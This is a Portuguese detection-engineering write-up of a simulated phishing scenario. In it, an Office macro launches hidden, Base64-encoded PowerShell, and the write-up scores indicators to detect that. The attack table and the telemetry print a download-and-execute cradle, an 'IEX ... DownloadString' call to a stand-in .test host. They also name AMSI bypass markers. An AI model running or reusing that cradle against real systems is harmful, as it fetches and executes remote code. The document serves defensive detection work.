# Cenário simulado — PowerShell suspeito (T1059.001)

> ⚠️ **100% laboratório / dados fictícios.** Hosts `*.contoso-lab.local`, domínios `.test` (reservados pela RFC 2606) e payloads inofensivos. Nenhum malware real é usado.

## Contexto

Uma analista financeira da **Contoso Lab** recebe um e-mail de phishing com `Fatura_Dezembro.docm`. Ao habilitar macros, o documento lança PowerShell para baixar e executar em memória o *stage 2* de um loader — técnica comum em campanhas de Emotet, Qakbot, IcedID e afins.

## Simulação do ataque (lab)

| Etapa | Ação | Observável em `DeviceProcessEvents` |
|---|---|---|
| 1 | Macro VBA chama `powershell.exe` | `InitiatingProcessFileName = WINWORD.EXE` |
| 2 | Janela oculta, sem perfil | `-nop -w hidden` |
| 3 | Payload ofuscado em Base64 (UTF-16LE) | `-enc SQBFAFgA...` |
| 4 | Payload decodificado: `IEX (New-Object Net.WebClient).DownloadString('http://update.contoso-lab.test/stage2.ps1')` | download cradle + execução em memória |
| 5 (variante) | Tentativa de bypass do AMSI antes do download | `AmsiUtils` / `amsiInitFailed` |

Para reproduzir em lab: VM Windows com Defender for Endpoint (trial/dev tenant) e um `.docm` de teste que execute **apenas** o comando acima apontando para um servidor HTTP local que devolve `Write-Host "lab"`. Alternativa: testes `T1059.001` do **Atomic Red Team**.

## Telemetria gerada

```text
DeviceName                       FileName        InitiatingProcessFileName  ProcessCommandLine
wks-fin-017.contoso-lab.local    powershell.exe  WINWORD.EXE                powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4A...
```

Saída da detecção (resumida):

```text
RiskScore  AlertSeverity  DecodedCommand
10         High           IEX (New-Object Net.WebClient).DownloadString('http://update.contoso-lab.test/stage2.ps1')
```

## Por que a detecção funciona (e evita falsos positivos)

| Indicador | Pontos | Por quê |
|---|---|---|
| `-EncodedCommand` | 2 | Ofuscação; comum em ataques, mas também em ferramentas de gestão |
| Download cradle | 2 | `Net.WebClient`, `iwr`, `DownloadString`... |
| Execução em memória | 2 | `IEX`, `Invoke-Expression`, `[ScriptBlock]::Create` |
| Bypass de AMSI | 3 | Praticamente nunca legítimo → força severidade High |
| Pai suspeito (Office/script hosts) | 2 | Office não deveria lançar PowerShell |
| Janela oculta / `-nop` / `-ep bypass` | 1 cada | Fracos isoladamente, relevantes combinados |

- **Nenhum indicador isolado alerta** (`minRiskScore = 4`): scripts de backup com `-ep bypass -nop` (score 2) e downloads simples de instaladores (score 2) passam silenciosamente.
- **Decodificação do Base64 na query**: o atacante codifica justamente para esconder `IEX`; a regra enxerga o conteúdo real.
- **Allowlist de processo pai** (SCCM/Intune/MDE Live Response) remove o maior volume de FP de `-EncodedCommand`.

## Lacunas conhecidas

- Ofuscação avançada (concatenação de strings, `Invoke-Obfuscation`, `-bxor`) pode escapar das regex → complementar com `DeviceEvents` (`ActionType == "PowerShellCommand"`) / Script Block Logging (Event ID 4104).
- Execução de PowerShell sem `powershell.exe` (System.Management.Automation via `rundll32`/C#) não é coberta.
